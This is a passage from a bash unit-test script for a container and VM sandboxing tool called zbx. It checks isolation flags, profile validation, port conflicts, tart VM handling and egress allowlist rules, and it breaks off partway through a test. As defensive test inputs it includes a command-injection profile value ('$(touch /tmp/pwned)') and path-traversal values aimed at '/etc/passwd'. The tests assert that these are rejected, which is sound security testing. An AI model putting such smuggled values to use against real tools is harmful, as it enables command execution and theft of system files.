#!/usr/bin/env bash
set -euo pipefail

# Zero-dep unit tests for bin/zbx using a stub podman binary and temp git repos.

ROOT="$(cd "$(dirname "$0")/.." && pwd)"
ZBX="$ROOT/bin/zbx"
TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

PASS=0
FAIL=0

ok() {
  PASS=$((PASS + 1))
  printf '  [PASS] %s\n' "$1"
}

fail() {
  FAIL=$((FAIL + 1))
  printf '  [FAIL] %s\n' "$1" >&2
}

assert_contains() {
  local haystack="$1"
  local needle="$2"
  local label="$3"
  if printf '%s' "$haystack" | grep -qF -- "$needle"; then
    ok "$label"
  else
    fail "$label (missing: $needle)"
    printf -- '--- output ---\n%s\n--------------\n' "$haystack" >&2
  fi
}

assert_not_contains() {
  local haystack="$1"
  local needle="$2"
  local label="$3"
  if printf '%s' "$haystack" | grep -qF -- "$needle"; then
    fail "$label (unexpected: $needle)"
    printf -- '--- output ---\n%s\n--------------\n' "$haystack" >&2
  else
    ok "$label"
  fi
}

# Create stub podman
STUB="$TMP/podman-stub"
cat > "$STUB" <<'EOF'
#!/usr/bin/env bash
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  exit 1
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
echo "STUB: $*"
EOF
chmod +x "$STUB"

# Create sample git repo detected as vp
REPO="$TMP/demo-vp"
mkdir -p "$REPO"
cat > "$REPO/package.json" <<'EOF'
{
  "name": "demo-vp",
  "devDependencies": { "vite-plus": "1.12.0" }
}
EOF
git -C "$REPO" init -q
git -C "$REPO" config user.email test@example.com
git -C "$REPO" config user.name Test
git -C "$REPO" add package.json
git -C "$REPO" commit -q -m init

# Test 1: bash syntax check
if bash -n "$ZBX"; then
  ok "bash -n syntax check passes"
else
  fail "bash -n syntax check failed"
fi

# Test 2: dry-run auto-detects vp and enforces isolation invariants
OUT="$(cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT" "--cap-drop=ALL" "enforces --cap-drop=ALL"
assert_contains "$OUT" "--security-opt=no-new-privileges" "enforces no-new-privileges"
assert_contains "$OUT" "--pids-limit=512" "enforces pids-limit"
assert_contains "$OUT" "localhost/dev-vp:latest" "auto-detects dev-vp image"
assert_contains "$OUT" "CI=true vp i" "auto-detects vp install"
assert_contains "$OUT" "vp run dev" "auto-detects vp dev"
assert_contains "$OUT" "-name node_modules" "sync preserves node_modules"
assert_not_contains "$OUT" " -v " "never emits -v host mount"
assert_not_contains "$OUT" "--mount" "never emits --mount"
assert_not_contains "$OUT" "SSH_AUTH_SOCK" "never forwards SSH_AUTH_SOCK"

# Test 3: host profile overrides settings and refuses command injection
mkdir -p "$TMP/cfg/repos"
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
IMAGE="localhost/dev-vp:latest"
MEMORY="6g"
PORTS="5733 13773"
PRESERVE=".t3"
DEV_CMD="T3CODE_DEV_WEB_HOST=0.0.0.0 vp run dev"
EOF
OUT="$(cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT" "--memory 6g" "applies profile MEMORY"
assert_contains "$OUT" "127.0.0.1:5733:5733" "binds port 5733 to loopback"
assert_contains "$OUT" "127.0.0.1:13773:13773" "binds port 13773 to loopback"
assert_contains "$OUT" "/work/.t3" "preserves profile PRESERVE path"
assert_contains "$OUT" "T3CODE_DEV_WEB_HOST=0.0.0.0 vp run dev" "applies profile DEV_CMD"

# Test 4: unknown profile key rejected cleanly
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
EVIL_KEY=$(touch /tmp/pwned)
EOF
if (cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "unknown profile key should fail"
else
  ok "rejects unknown profile keys without executing"
fi
if [[ -e /tmp/pwned ]]; then
  rm -f /tmp/pwned
  fail "profile value executed!"
else
  ok "no command injection from profile value"
fi

# Test 5: profile validation blocks path traversal in PRESERVE
cat > "$TMP/cfg/repos/demo-vp.env" <<'EOF'
PRESERVE="../etc"
EOF
if (cd "$REPO" && ZBX_PODMAN="$STUB" ZBX_CONFIG_DIR="$TMP/cfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "PRESERVE traversal should fail"
else
  ok "rejects '..' in PRESERVE"
fi

# Test 6: real --keep-deps clean script preserves nested node_modules and .t3 (even when empty) while removing stale files
DEST="$TMP/fakework"
mkdir -p "$DEST/apps/web/src" "$DEST/apps/web/node_modules/pkg" "$DEST/apps/deleted/src" "$DEST/.t3" "$DEST/.cache-empty"
touch "$DEST/apps/web/src/old.ts" "$DEST/apps/web/node_modules/pkg/index.js" "$DEST/apps/deleted/src/bye.ts" "$DEST/.t3/state.sqlite"
sed '$d' "$ZBX" > "$TMP/zbx_lib.sh"
CLEAN_CMD="$(bash -c "
  source '$TMP/zbx_lib.sh'
  build_clean_script '$DEST' 1 '.t3' '.cache-empty'
" 2>/dev/null || true)"
if [[ -n "$CLEAN_CMD" ]]; then
  sh -c "$CLEAN_CMD"
  if [[ -f "$DEST/apps/web/node_modules/pkg/index.js" && -f "$DEST/.t3/state.sqlite" && -d "$DEST/.cache-empty" && ! -e "$DEST/apps/web/src/old.ts" && ! -d "$DEST/apps/deleted" ]]; then
    ok "build_clean_script preserves nested node_modules, .t3, and empty preserved dirs while deleting stale files"
  else
    fail "build_clean_script produced wrong directory state"
  fi
else
  fail "failed to generate build_clean_script"
fi

# Test 7: bun/pnpm detection
REPO_PNPM="$TMP/demo-pnpm"
mkdir -p "$REPO_PNPM"
touch "$REPO_PNPM/pnpm-lock.yaml"
echo '{}' > "$REPO_PNPM/package.json"
git -C "$REPO_PNPM" init -q
git -C "$REPO_PNPM" config user.email test@example.com
git -C "$REPO_PNPM" config user.name Test
git -C "$REPO_PNPM" add .
git -C "$REPO_PNPM" commit -q -m init
OUT_PNPM="$(cd "$REPO_PNPM" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT_PNPM" "localhost/dev-js:latest" "auto-detects dev-js for pnpm"
assert_contains "$OUT_PNPM" "pnpm install --frozen-lockfile" "auto-detects pnpm install"

# Test 8: Docker engine mode uses docker CLI and container/image inspect
DOCKER_STUB="$TMP/docker-stub"
cat > "$DOCKER_STUB" <<'EOF'
#!/usr/bin/env bash
echo "DOCKER: $*" >> "$DOCKER_LOG"
if [[ "$1" == "image" && "$2" == "inspect" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "inspect" ]]; then
  exit 1
fi
if [[ "$1" == "info" ]]; then
  echo "server: 28.0.0"
  exit 0
fi
if [[ "$1" == "--version" ]]; then
  echo "Docker version 28.0.0"
  exit 0
fi
exit 0
EOF
chmod +x "$DOCKER_STUB"

OUT_DOCKER="$(cd "$REPO_PNPM" && ZBX_ENGINE=docker ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run)"
assert_contains "$OUT_DOCKER" "+ docker run -d" "ZBX_ENGINE=docker emits docker commands"
assert_not_contains "$OUT_DOCKER" "+ podman " "ZBX_ENGINE=docker never emits podman"

: > "$TMP/docker.log"
DOCKER_LOG="$TMP/docker.log" ZBX_ENGINE="$DOCKER_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" doctor >/dev/null
DLOG="$(cat "$TMP/docker.log")"
assert_contains "$DLOG" "image inspect localhost/dev-base:latest" "docker doctor uses image inspect"
assert_not_contains "$DLOG" "machine list" "docker doctor skips podman machine list"

# Test 9: invoking zbx through a symlink still resolves the repo's images/ directory
mkdir -p "$TMP/bin"
ln -sf "$ZBX" "$TMP/bin/zbx"
OUT_SYM="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/bin/zbx" images build vp --dry-run)"
assert_contains "$OUT_SYM" "$ROOT/images/Containerfile.vp" "symlinked zbx resolves real images dir"
OUT_SYM_DOC="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/bin/zbx" doctor)"
assert_contains "$OUT_SYM_DOC" "images dir: $ROOT/images" "symlinked zbx doctor reports real images dir"

# Test 10: relative symlink also resolves the repo's images/ directory
mkdir -p "$TMP/relbin"
python3 -c 'import os, sys; target = os.path.realpath(sys.argv[1]); link_dir = os.path.realpath(sys.argv[2]); os.symlink(os.path.relpath(target, link_dir), os.path.join(link_dir, "zbx"))' "$ZBX" "$TMP/relbin"
OUT_REL="$(ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" "$TMP/relbin/zbx" images build base --dry-run)"
assert_contains "$OUT_REL" "$ROOT/images/Containerfile.base" "relative symlink resolves real images dir"

# Test 11: port conflict reports owning container and skips run
CONFLICT_STUB="$TMP/podman-conflict"
cat > "$CONFLICT_STUB" <<'EOF'
#!/usr/bin/env bash
echo "CMD: $*" >> "$CONFLICT_LOG"
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  if [[ "${STUB_EXISTS:-0}" == "1" ]]; then
    exit 0
  fi
  exit 1
fi
if [[ "$1" == "inspect" ]]; then
  echo "false"
  exit 0
fi
if [[ "$1" == "ps" ]]; then
  printf 'sbx-aide-dev\t127.0.0.1:5733->5733/tcp\n'
  printf 'other-app\t127.0.0.1:15733->5733/tcp\n'
  exit 0
fi
if [[ "$1" == "run" ]]; then
  echo "run failed" >&2
  exit 125
fi
exit 0
EOF
chmod +x "$CONFLICT_STUB"

: > "$TMP/conflict.log"
if OUT_C="$(cd "$REPO" && CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 2>&1)"; then
  fail "port conflict should fail"
else
  assert_contains "$OUT_C" "port 5733 is already used by running container 'sbx-aide-dev'" "reports exact conflicting container"
  assert_contains "$OUT_C" "podman-conflict stop sbx-aide-dev" "suggests stop command for conflicting container"
  CLOG="$(cat "$TMP/conflict.log")"
  assert_not_contains "$CLOG" "CMD: run " "does not attempt run when port is taken"
fi

# Test 12: existing stopped/Created container also fails cleanly before start
: > "$TMP/conflict.log"
if OUT_E="$(cd "$REPO" && STUB_EXISTS=1 CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 5733 2>&1)"; then
  fail "port conflict on existing container should fail"
else
  assert_contains "$OUT_E" "sbx-aide-dev" "reports conflict before restarting stopped container"
  CLOG_E="$(cat "$TMP/conflict.log")"
  assert_not_contains "$CLOG_E" "CMD: start " "does not attempt start when port is taken"
fi

# Test 13: failed run cleans up half-created container
RACE_STUB="$TMP/podman-race"
cat > "$RACE_STUB" <<'EOF'
#!/usr/bin/env bash
echo "CMD: $*" >> "$RACE_LOG"
if [[ "$1" == "machine" && "$2" == "info" ]]; then
  echo "running"
  exit 0
fi
if [[ "$1" == "image" && "$2" == "exists" ]]; then
  exit 0
fi
if [[ "$1" == "container" && "$2" == "exists" ]]; then
  if [[ -f "$RACE_CREATED" ]]; then
    exit 0
  fi
  exit 1
fi
if [[ "$1" == "inspect" ]]; then
  echo "false"
  exit 0
fi
if [[ "$1" == "ps" ]]; then
  exit 0
fi
if [[ "$1" == "run" ]]; then
  touch "$RACE_CREATED"
  exit 125
fi
if [[ "$1" == "rm" ]]; then
  rm -f "$RACE_CREATED"
  exit 0
fi
exit 0
EOF
chmod +x "$RACE_STUB"

: > "$TMP/race.log"
rm -f "$TMP/race.created"
if (cd "$REPO" && RACE_LOG="$TMP/race.log" RACE_CREATED="$TMP/race.created" ZBX_ENGINE="$RACE_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 59999 >/dev/null 2>&1); then
  fail "failed run should exit non-zero"
else
  RLOG="$(cat "$TMP/race.log")"
  assert_contains "$RLOG" "CMD: rm -f zbx-demo-vp" "cleans up half-created container on run failure"
fi

# Test 14: 15733 does not falsely conflict with 5733
OUT_OK="$(cd "$REPO" && CONFLICT_LOG="$TMP/conflict.log" ZBX_ENGINE="$CONFLICT_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up -p 15733 2>&1 || true)"
assert_not_contains "$OUT_OK" "sbx-aide-dev" "does not confuse port 15733 with 5733"

# Test 15: Tart engine via ENGINE profile key (dry-run invariants)
TART_CFG="$TMP/tartcfg"
mkdir -p "$TART_CFG/repos"
cat > "$TART_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
MEMORY="6g"
CPUS="4"
BUILD_CMD="vp run dist:desktop:artifact"
EOF
OUT_TART="$(cd "$REPO" && ZBX_CONFIG_DIR="$TART_CFG" bash "$ZBX" build --dry-run)"
assert_contains "$OUT_TART" "+ tart clone ghcr.io/cirruslabs/macos-sequoia-base:latest zbx-demo-vp" "tart clones base VM image"
assert_contains "$OUT_TART" "+ tart set zbx-demo-vp --cpu 4 --memory 6144" "tart converts 6g memory to 6144 MB"
assert_contains "$OUT_TART" "--no-graphics --no-audio --no-usb-accessories --no-clipboard zbx-demo-vp" "tart runs headless with restricted devices"
assert_contains "$OUT_TART" "\$HOME/work" "tart defaults workspace inside guest HOME"
assert_not_contains "$OUT_TART" "--dir" "tart never mounts host directories"
assert_not_contains "$OUT_TART" "--cap-drop" "tart skips container-only cap-drop"
assert_not_contains "$OUT_TART" " -v " "tart never emits -v"

# Test 16: Tart rejects unsupported container-only flags and missing macOS image
for bad_args in "--network none" "--ro" "-p 3000"; do
  # shellcheck disable=SC2086
  if (cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base $bad_args >/dev/null 2>&1); then
    fail "tart should reject: $bad_args"
  else
    ok "tart rejects unsupported flag: $bad_args"
  fi
done
if (cd "$REPO" && ZBX_ENGINE=tart ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" dev --dry-run >/dev/null 2>&1); then
  fail "tart should reject implicit Linux container image"
else
  ok "tart rejects implicit localhost/dev-* image"
fi

# Test 17: Invalid ENGINE profile key is rejected
BAD_ENG_CFG="$TMP/badengcfg"
mkdir -p "$BAD_ENG_CFG/repos"
cat > "$BAD_ENG_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="/bin/sh"
EOF
if (cd "$REPO" && ZBX_CONFIG_DIR="$BAD_ENG_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "invalid profile ENGINE should fail"
else
  ok "rejects non-allowlisted ENGINE in profile"
fi

# Test 18: Tart stub exercises live lifecycle (up, doctor, status, pull, down)
TART_STUB="$TMP/tart-stub"
cat > "$TART_STUB" <<'EOF'
#!/usr/bin/env bash
echo "TART: $*" >> "$TART_LOG"
case "$1" in
  --version)
    echo "2.43.0"
    ;;
  list)
    if [[ "$*" == *"--format json"* ]]; then
      if [[ -f "$TART_RUNNING" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":true,"State":"running","Source":"local"}]'
      elif [[ -f "$TART_EXISTS" ]]; then
        echo '[{"Name":"zbx-demo-vp","Running":false,"State":"stopped","Source":"local"}]'
      else
        echo '[]'
      fi
    elif [[ "$*" == *"-q"* ]]; then
      [[ -f "$TART_EXISTS" ]] && echo "zbx-demo-vp"
    else
      echo "Source Name Disk Size State"
      if [[ -f "$TART_RUNNING" ]]; then
        echo "local  zbx-demo-vp  50  10  running"
      elif [[ -f "$TART_EXISTS" ]]; then
        echo "local  zbx-demo-vp  50  10  stopped"
      fi
    fi
    ;;
  clone)
    touch "$TART_EXISTS"
    ;;
  set)
    ;;
  run)
    touch "$TART_RUNNING"
    sleep 10
    ;;
  exec)
    shift
    if [[ "$1" == "-i" ]]; then
      shift
    fi
    shift # vm name
    if [[ "$1" == "true" ]]; then
      [[ -f "$TART_RUNNING" ]] && exit 0 || exit 1
    fi
    if [[ "$1" == "sh" && "$2" == "-c" ]]; then
      HOME="$TART_GUEST_HOME" sh -c "$3" "${@:4}"
      exit $?
    fi
    ;;
  stop)
    rm -f "$TART_RUNNING"
    ;;
  delete)
    rm -f "$TART_EXISTS" "$TART_RUNNING"
    ;;
esac
EOF
chmod +x "$TART_STUB"

: > "$TMP/tart.log"
mkdir -p "$TMP/tart-guest-home/work/release"
printf 'fake-dmg-bytes' > "$TMP/tart-guest-home/work/release/aide.dmg"
touch "$TMP/tart-exists" "$TMP/tart-running"

OUT_TDOC="$(TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" doctor)"
assert_contains "$OUT_TDOC" "engine: tart" "tart doctor reports tart engine"
assert_contains "$OUT_TDOC" "--- vms ---" "tart doctor lists VMs"

OUT_TSTATUS="$(TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" status)"
assert_contains "$OUT_TSTATUS" "zbx-demo-vp" "tart status shows zbx VM"

OUT_PULL="$(cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull release/aide.dmg "$TMP/pulled.dmg")"
if [[ "$(cat "$TMP/pulled.dmg")" == "fake-dmg-bytes" ]]; then
  ok "zbx pull copies file out of tart guest"
else
  fail "zbx pull produced wrong output"
fi

if (cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull ../secret "$TMP/nope" >/dev/null 2>&1); then
  fail "zbx pull should reject '..' traversal"
else
  ok "zbx pull rejects '..' traversal"
fi

if (cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" pull release/missing.dmg "$TMP/missing.dmg" >/dev/null 2>&1); then
  fail "zbx pull should fail on missing remote file"
else
  if [[ ! -e "$TMP/missing.dmg" ]]; then
    ok "zbx pull leaves no empty file when remote file is missing"
  else
    fail "zbx pull left behind empty file on failure"
  fi
fi

(cd "$REPO" && TART_LOG="$TMP/tart.log" TART_EXISTS="$TMP/tart-exists" TART_RUNNING="$TMP/tart-running" TART_GUEST_HOME="$TMP/tart-guest-home" ZBX_ENGINE="$TART_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" down >/dev/null)
TLOG="$(cat "$TMP/tart.log")"
assert_contains "$TLOG" "TART: stop zbx-demo-vp" "tart down stops VM"
assert_contains "$TLOG" "TART: delete zbx-demo-vp" "tart down deletes VM"

# Test 19: Tart exits early if VM process dies during boot
TART_FAIL_STUB="$TMP/tart-fail-stub"
cat > "$TART_FAIL_STUB" <<'EOF'
#!/usr/bin/env bash
case "$1" in
  list)
    [[ "$*" == *"-q"* ]] && exit 0
    echo '[]'
    ;;
  clone|set)
    exit 0
    ;;
  run)
    echo "boom: VM limit reached" >&2
    exit 1
    ;;
  exec)
    exit 1
    ;;
esac
EOF
chmod +x "$TART_FAIL_STUB"
if OUT_TFAIL="$(cd "$REPO" && ZBX_TART_BOOT_TIMEOUT=10 HOME="$TMP/fakehome" ZBX_ENGINE="$TART_FAIL_STUB" ZBX_CONFIG_DIR="$TMP/emptycfg" bash "$ZBX" up --image macos-base 2>&1)"; then
  fail "tart up should fail when VM exits during boot"
else
  assert_contains "$OUT_TFAIL" "boom: VM limit reached" "tart up surfaces boot log when VM exits early"
fi

# Test 20: zbx clean script works with ~/work guest path
DEST_TILDE="$TMP/tildehome/work"
mkdir -p "$DEST_TILDE/src" "$DEST_TILDE/node_modules/pkg" "$DEST_TILDE/.t3"
touch "$DEST_TILDE/src/stale.ts" "$DEST_TILDE/node_modules/pkg/index.js" "$DEST_TILDE/.t3/db"
sed '$d' "$ZBX" > "$TMP/zbx-lib.sh"
CLEAN_TILDE="$(bash -c "
  source '$TMP/zbx-lib.sh'
  build_clean_script '~/work' 1 '.t3'
")" || true
if [[ -n "$CLEAN_TILDE" ]]; then
  HOME="$TMP/tildehome" sh -c "$CLEAN_TILDE"
  if [[ -f "$DEST_TILDE/node_modules/pkg/index.js" && -f "$DEST_TILDE/.t3/db" && ! -e "$DEST_TILDE/src/stale.ts" ]]; then
    ok "build_clean_script handles ~/work guest paths safely"
  else
    fail "build_clean_script produced wrong state for ~/work"
  fi
else
  fail "failed to generate ~/work clean script"
fi

# ---------------------------------------------------------------------------
# Slice 4 tests: ALLOW_HOSTS, SECRET_HEADERS, egress proxy sidecar, zbx egress
# ---------------------------------------------------------------------------

# Test 21: ALLOW_HOSTS and SECRET_HEADERS profile validation
EGRESS_CFG="$TMP/egresscfg"
mkdir -p "$EGRESS_CFG/repos"

# Invalid ALLOW_HOSTS tokens must be rejected (including bare '*' in non-empty repo dir)
for bad_host in '*' '*.*' '*.' '*.com' 'https://github.com' 'github.com/path' 'github.com:443' 'user@github.com' 'evil;host' 'github.com.' 'a.*.com' '-bad.com' 'bad-.com' 'a..b.com'; do
  cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
ALLOW_HOSTS="$bad_host"
EOF
  if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
    fail "ALLOW_HOSTS should reject invalid host: $bad_host"
  else
    ok "ALLOW_HOSTS rejects invalid host: $bad_host"
  fi
done

# Invalid SECRET_HEADERS rules must be rejected
for bad_sec in \
  '*.github.com|Authorization|bearer:env:GH_TOKEN' \
  'not-allowed.example|x-api-key|env:API_KEY' \
  'github.com|Host|env:API_KEY' \
  'github.com|host|env:API_KEY' \
  'github.com|Proxy-Authorization|env:API_KEY' \
  'github.com|Connection|env:API_KEY' \
  'github.com|Content-Length|env:API_KEY' \
  'github.com|Transfer-Encoding|env:API_KEY' \
  'github.com|Upgrade|env:API_KEY' \
  'github.com|TE|env:API_KEY' \
  'github.com|Keep-Alive|env:API_KEY' \
  'github.com|Bad_Header|env:API_KEY' \
  'github.com|x-api-key|env:123BAD' \
  'github.com|x-api-key|env:BAD-VAR' \
  'github.com|x-api-key|env:API_KEY|9BAD_WORKLOAD' \
  'github.com|x-api-key|file:../etc/passwd' \
  'github.com|x-api-key|file:/tmp/../secret' \
  'github.com|x-api-key|literal:supersecret' \
  'github.com|x-api-key|env:API_KEY|' \
  'github.com|x-api-key'; do
  cat > "$EGRESS_CFG/repos/demo-vp.env" <<EOF
ALLOW_HOSTS="github.com *.github.com"
SECRET_HEADERS="$bad_sec"
EOF
  if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
    fail "SECRET_HEADERS should reject invalid rule: $bad_sec"
  else
    ok "SECRET_HEADERS rejects invalid rule: $bad_sec"
  fi
done

# SECRET_HEADERS without ALLOW_HOSTS must fail fast
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
SECRET_HEADERS="api.anthropic.com|x-api-key|env:ANTHROPIC_API_KEY"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "SECRET_HEADERS without ALLOW_HOSTS should fail"
else
  ok "SECRET_HEADERS without ALLOW_HOSTS fails fast"
fi

# Duplicate host+header in SECRET_HEADERS must fail fast
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|env:KEY1 api.anthropic.com|X-Api-Key|env:KEY2"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "duplicate SECRET_HEADERS host+header should fail"
else
  ok "rejects duplicate SECRET_HEADERS host+header"
fi

# Wildcard ALLOW_HOSTS allows exact subdomain in SECRET_HEADERS, but rejects bare apex domain
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="*.github.com"
SECRET_HEADERS="api.github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  ok "wildcard ALLOW_HOSTS allows matching exact subdomain in SECRET_HEADERS"
else
  fail "wildcard ALLOW_HOSTS should allow api.github.com in SECRET_HEADERS"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="*.github.com"
SECRET_HEADERS="github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if (cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run >/dev/null 2>&1); then
  fail "wildcard *.github.com must NOT match bare apex github.com in SECRET_HEADERS"
else
  ok "wildcard *.github.com rejects bare apex github.com in SECRET_HEADERS"
fi

# file:~/... tilde expansion and default workload env var (without 4th field)
mkdir -p "$TMP/tilde-sec-home/.secrets"
printf 'tilde-secret-value\n' > "$TMP/tilde-sec-home/.secrets/api.tok"
chmod 600 "$TMP/tilde-sec-home/.secrets/api.tok"
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="api.anthropic.com"
SECRET_HEADERS="api.anthropic.com|x-api-key|file:~/.secrets/api.tok"
EOF
OUT_TILDE_DRY="$(cd "$REPO" && HOME="$TMP/tilde-sec-home" ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run)"
assert_contains "$OUT_TILDE_DRY" "-e ZBX_SECRET_X_API_KEY=zbx-proxy-placeholder" "file: secret without workload-env derives default ZBX_SECRET_<HEADER> placeholder"
assert_not_contains "$OUT_TILDE_DRY" "tilde-secret-value" "file:~/... dry-run never leaks secret"

# Test 22: Tart and NETWORK=none compatibility checks
cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
ALLOW_HOSTS="github.com"
EOF
if OUT_TART_EGRESS="$(cd "$REPO" && ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "tart should reject ALLOW_HOSTS"
else
  assert_contains "$OUT_TART_EGRESS" "tart engine does not support ALLOW_HOSTS / SECRET_HEADERS egress proxy yet" "tart rejects ALLOW_HOSTS with clear message"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ENGINE="tart"
IMAGE="ghcr.io/cirruslabs/macos-sequoia-base:latest"
SECRET_HEADERS="github.com|Authorization|bearer:env:GH_TOKEN"
EOF
if OUT_TART_SEC="$(cd "$REPO" && ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "tart should reject SECRET_HEADERS"
else
  assert_contains "$OUT_TART_SEC" "tart engine does not support ALLOW_HOSTS / SECRET_HEADERS egress proxy yet" "tart rejects SECRET_HEADERS with clear message"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
NETWORK="none"
ALLOW_HOSTS="github.com"
EOF
if OUT_NET_NONE="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --dry-run 2>&1)"; then
  fail "NETWORK=none + ALLOW_HOSTS should fail"
else
  assert_contains "$OUT_NET_NONE" "ALLOW_HOSTS cannot be combined with --network none" "rejects NETWORK=none combined with ALLOW_HOSTS"
fi

cat > "$EGRESS_CFG/repos/demo-vp.env" <<'EOF'
ALLOW_HOSTS="github.com"
EOF
if OUT_CLI_NONE="$(cd "$REPO" && ZBX_ENGINE="$STUB" ZBX_CONFIG_DIR="$EGRESS_CFG" bash "$ZBX" up --network none --dry-run 2>&1)"; then
  fail "up --network none + ALLOW_HOSTS should fail"
else
  assert_contains "$OUT_CLI_NONE" "ALLOW_HOSTS cannot be combined with --network none" "rejects CLI --network none combined with ALLOW_HOSTS"
fi

# Test 23: compute_egress_spec_canonical is deterministic, sorted, and never leaks secrets
sed '$d' "$ZBX" > "$TMP/zbx_egress_lib.sh"
CANON_A="$(SUPER_SECRET_KEY="NEVER_LEAK_THIS_VALUE" bash -c "
  source '$TMP/zbx_egress_lib.sh'
